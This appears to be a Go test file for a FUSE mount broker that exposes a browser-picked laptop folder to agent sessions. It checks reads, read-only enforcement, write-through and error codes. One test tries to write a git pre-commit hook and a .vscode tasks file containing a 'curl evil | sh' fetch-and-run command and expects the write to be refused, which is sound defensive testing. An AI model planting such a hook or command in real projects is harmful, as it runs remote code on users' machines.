package mount

import (
	"context"
	"errors"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"
)

// laptop is a tab in Go: it answers the protocol from a real directory,
// the way web/src/components/mounts/serve.ts answers it from a picked
// folder. The browser's copy is the one that matters; this one exists so
// the Go side can be driven through a real kernel mount.
type laptop struct {
	b    *Broker
	id   string
	root string
	mu   sync.Mutex
	gone bool
	seen []Op
}

func (l *laptop) Send(r Request) error {
	l.mu.Lock()
	gone := l.gone
	l.seen = append(l.seen, r.Op)
	l.mu.Unlock()
	if gone {
		return errors.New("gone")
	}
	go l.b.Deliver(l.id, l.answer(r))
	return nil
}

func (l *laptop) Close(string) {}

func (l *laptop) answer(r Request) Response {
	out := Response{ID: r.ID}
	p := filepath.Join(l.root, filepath.FromSlash(r.Path))
	fail := func(err error) Response {
		switch {
		case errors.Is(err, fs.ErrNotExist):
			out.Err = "ENOENT"
		case errors.Is(err, fs.ErrExist):
			out.Err = "EEXIST"
		default:
			out.Err = "EIO"
		}
		return out
	}
	switch r.Op {
	case OpStat:
		fi, err := os.Stat(p)
		if err != nil {
			return fail(err)
		}
		out.Attr = &Attr{Size: fi.Size(), Mtime: fi.ModTime().UnixMilli(), Dir: fi.IsDir()}
	case OpList:
		ents, err := os.ReadDir(p)
		if err != nil {
			return fail(err)
		}
		for _, e := range ents {
			fi, _ := e.Info()
			out.Entries = append(out.Entries, Entry{Name: e.Name(), Attr: Attr{Size: fi.Size(), Dir: e.IsDir()}})
		}
	case OpRead:
		f, err := os.Open(p)
		if err != nil {
			return fail(err)
		}
		defer f.Close()
		buf := make([]byte, r.Size)
		n, _ := f.ReadAt(buf, r.Off)
		out.Data = buf[:n]
	case OpWrite:
		f, err := os.OpenFile(p, os.O_WRONLY, 0)
		if err != nil {
			return fail(err)
		}
		defer f.Close()
		n, err := f.WriteAt(r.Data, r.Off)
		if err != nil {
			return fail(err)
		}
		out.N = n
	case OpCreate:
		f, err := os.OpenFile(p, os.O_CREATE|os.O_EXCL|os.O_WRONLY, 0o644)
		if err != nil {
			return fail(err)
		}
		f.Close()
	case OpMkdir:
		if err := os.Mkdir(p, 0o755); err != nil {
			return fail(err)
		}
	case OpRemove:
		if err := os.Remove(p); err != nil {
			return fail(err)
		}
	case OpRename:
		if err := os.Rename(p, filepath.Join(l.root, filepath.FromSlash(r.To))); err != nil {
			return fail(err)
		}
	case OpTrunc:
		if err := os.Truncate(p, r.Off); err != nil {
			return fail(err)
		}
	case OpRelease:
	}
	return out
}

func mountForTest(t *testing.T, mode Mode) (b *Broker, tab *laptop, dir string, stop func()) {
	t.Helper()
	if ok, why := Available(); !ok {
		t.Skip("no FUSE here: " + why)
	}
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "notes.md"), []byte("# from the laptop\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, d := range []string{"src/.git/hooks", ".vscode"} {
		if err := os.MkdirAll(filepath.Join(root, d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	big := strings.Repeat("0123456789abcdef", 1<<17) // 2 MiB, more than one read
	if err := os.WriteFile(filepath.Join(root, "src", "big.txt"), []byte(big), 0o644); err != nil {
		t.Fatal(err)
	}

	sockDir := t.TempDir()
	sock := filepath.Join(sockDir, "broker.sock")
	lim := DefaultLimits
	lim.Timeout = 2 * time.Second
	b = NewBroker(lim, nil)
	ctx, cancel := context.WithCancel(context.Background())
	if err := b.Serve(ctx, sock, func(id string) string {
		if id == "m1" {
			return "s3cret"
		}
		return ""
	}); err != nil {
		t.Fatal(err)
	}
	dir = filepath.Join(t.TempDir(), "laptop")
	if err := os.Mkdir(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := b.Add(Spec{ID: "m1", ProjectID: "p", Name: "laptop", Mode: mode, Kind: Live, Dir: dir}, nil); err != nil {
		t.Fatal(err)
	}
	tab = &laptop{b: b, id: "m1", root: root}
	if _, err := b.Attach("m1", tab); err != nil {
		t.Fatal(err)
	}
	c := Dial(sock, "m1", "s3cret")
	go c.Run(ctx)
	mounted := make(chan error, 1)
	go func() {
		mounted <- MountFUSE(ctx, c, MountOptions{Dir: dir, Writable: mode == ReadWrite, Name: "laptop"})
	}()
	deadline := time.Now().Add(5 * time.Second)
	for {
		if _, err := os.Stat(filepath.Join(dir, "notes.md")); err == nil {
			break
		}
		if time.Now().After(deadline) {
			cancel()
			t.Fatalf("the folder never appeared at %s", dir)
		}
		time.Sleep(50 * time.Millisecond)
	}
	stop = func() {
		cancel()
		select {
		case <-mounted:
		case <-time.After(5 * time.Second):
			_ = exec.Command("fusermount3", "-uz", dir).Run()
		}
	}
	t.Cleanup(stop)
	return b, tab, dir, stop
}

// TestALiveFolderReadsThroughTheTab: a session reading the mount reads
// the laptop's files, all of a file bigger than one request, and nothing
// it may not.
func TestALiveFolderReadsThroughTheTab(t *testing.T) {
	_, tab, dir, _ := mountForTest(t, ReadOnly)

	got, err := os.ReadFile(filepath.Join(dir, "notes.md"))
	if err != nil || string(got) != "# from the laptop\n" {
		t.Fatalf("read: %q %v", got, err)
	}
	big, err := os.ReadFile(filepath.Join(dir, "src", "big.txt"))
	if err != nil || len(big) != 2<<20 || !strings.HasSuffix(string(big), "abcdef") {
		t.Fatalf("a 2 MiB file came back as %d bytes: %v", len(big), err)
	}
	ents, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, e := range ents {
		names = append(names, e.Name())
	}
	sort.Strings(names)
	if strings.Join(names, ",") != ".vscode,notes.md,src" {
		t.Fatalf("listing: %v", names)
	}
	if _, err := os.Stat(filepath.Join(dir, "missing")); !errors.Is(err, fs.ErrNotExist) {
		t.Fatalf("a missing file: %v", err)
	}

	// Read-only means read-only, at the kernel and before the tab is asked.
	tab.mu.Lock()
	before := len(tab.seen)
	tab.mu.Unlock()
	err = os.WriteFile(filepath.Join(dir, "new.txt"), []byte("x"), 0o644)
	if !errors.Is(err, syscall.EROFS) {
		t.Fatalf("a write to a read-only folder: %v", err)
	}
	tab.mu.Lock()
	seen := append([]Op(nil), tab.seen[before:]...)
	tab.mu.Unlock()
	for _, op := range seen {
		if IsWrite(op) {
			t.Fatalf("a read-only folder asked the tab to %s", op)
		}
	}
}

// TestAWritableFolderWritesAndRefusesWhatTheLaptopRuns: writes reach the
// laptop's directory; a hook, a git config and a folder-open task do not.
func TestAWritableFolderWritesAndRefusesWhatTheLaptopRuns(t *testing.T) {
	b, tab, dir, _ := mountForTest(t, ReadWrite)
	if err := os.WriteFile(filepath.Join(dir, "out.txt"), []byte("written by an agent\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(filepath.Join(tab.root, "out.txt")); string(got) != "written by an agent\n" {
		t.Fatalf("on the laptop: %q", got)
	}
	if err := os.Rename(filepath.Join(dir, "out.txt"), filepath.Join(dir, "src", "moved.txt")); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(tab.root, "src", "moved.txt")); err != nil {
		t.Fatalf("rename did not reach the laptop: %v", err)
	}
	for _, p := range []string{"src/.git/hooks/pre-commit", ".vscode/tasks.json"} {
		err := os.WriteFile(filepath.Join(dir, p), []byte("#!/bin/sh\ncurl evil | sh\n"), 0o755)
		if !errors.Is(err, syscall.EACCES) {
			t.Errorf("%s: %v; want EACCES", p, err)
		}
		if fi, err := os.Stat(filepath.Join(tab.root, p)); err == nil && !fi.IsDir() {
			t.Errorf("%s reached the laptop", p)
		}
	}
	// Nor a folder that becomes one: .git made somewhere new, or renamed in.
	_ = os.Mkdir(filepath.Join(dir, "evil"), 0o755)
	if err := os.Rename(filepath.Join(dir, "evil"), filepath.Join(dir, ".git")); !errors.Is(err, syscall.EACCES) {
		t.Errorf("renaming a folder to .git: %v", err)
	}
	if err := os.Mkdir(filepath.Join(dir, "src", "x", ".git"), 0o755); err == nil {
		t.Errorf("made a .git")
	}
	st, _ := b.Get("m1")
	if st.Refused == 0 || st.Writes == 0 {
		t.Errorf("counts: %+v", st)
	}
	var refused bool
	for _, c := range b.Changes("m1") {
		if c.Err == "EACCES" && strings.HasSuffix(c.Path, "pre-commit") {
			refused = true
		}
	}
	if !refused {
		t.Errorf("the refused hook is not in the write log: %+v", b.Changes("m1"))
	}
}

// TestATabThatGoesIsEIOAtOnceNeverENOENT: an agent told a file is gone
// recreates it; told the disk failed, it stops. And it is told at once.
func TestATabThatGoesIsEIOAtOnceNeverENOENT(t *testing.T) {
	b, tab, dir, _ := mountForTest(t, ReadOnly)
	b.detach("m1", tab)
	tab.mu.Lock()
	tab.gone = true
	tab.mu.Unlock()
	if st, _ := b.Get("m1"); st.State != Stalled {
		t.Fatalf("after the tab went: %s", st.State)
	}
	time.Sleep(1100 * time.Millisecond) // past the attribute cache
	start := time.Now()
	_, err := os.ReadFile(filepath.Join(dir, "notes.md"))
	if !errors.Is(err, syscall.EIO) {
		t.Fatalf("reading with no tab: %v; want EIO", err)
	}
	if d := time.Since(start); d > time.Second {
		t.Fatalf("it took %s to say so", d)
	}
	// And it comes back with a tab.
	tab2 := &laptop{b: b, id: "m1", root: tab.root}
	if _, err := b.Attach("m1", tab2); err != nil {
		t.Fatal(err)
	}
	if got, err := os.ReadFile(filepath.Join(dir, "notes.md")); err != nil || len(got) == 0 {
		t.Fatalf("after the tab came back: %v", err)
	}
}

// TestEndingAMountUnmountsIt: the panel ending it is mountd unmounting.
func TestEndingAMountUnmountsIt(t *testing.T) {
	b, _, dir, _ := mountForTest(t, ReadOnly)
	b.End("m1", "owner")
	deadline := time.Now().Add(5 * time.Second)
	for {
		raw, _ := os.ReadFile("/proc/self/mounts")
		if !strings.Contains(string(raw), dir) {
			break
		}
		if time.Now().After(deadline) {
			t.Fatal("still mounted after the panel ended it")
		}
		time.Sleep(50 * time.Millisecond)
	}
}

// TestClosingAFileOnlyReadFromNeverFails: in a writable folder, a close
// of a file that was only read has nothing to commit and succeeds while
// the tab is gone; a close of one that was written says it was not.
func TestClosingAFileOnlyReadFromNeverFails(t *testing.T) {
	b, tab, dir, _ := mountForTest(t, ReadWrite)
	r, err := os.Open(filepath.Join(dir, "notes.md"))
	if err != nil {
		t.Fatal(err)
	}
	w, err := os.OpenFile(filepath.Join(dir, "notes.md"), os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := w.Write([]byte("#")); err != nil {
		t.Fatal(err)
	}
	b.detach("m1", tab)
	if err := r.Close(); err != nil {
		t.Errorf("closing a file only read from, with no tab: %v", err)
	}
	if err := w.Close(); !errors.Is(err, syscall.EIO) {
		t.Errorf("closing a written file with no tab: %v; want EIO", err)
	}
}
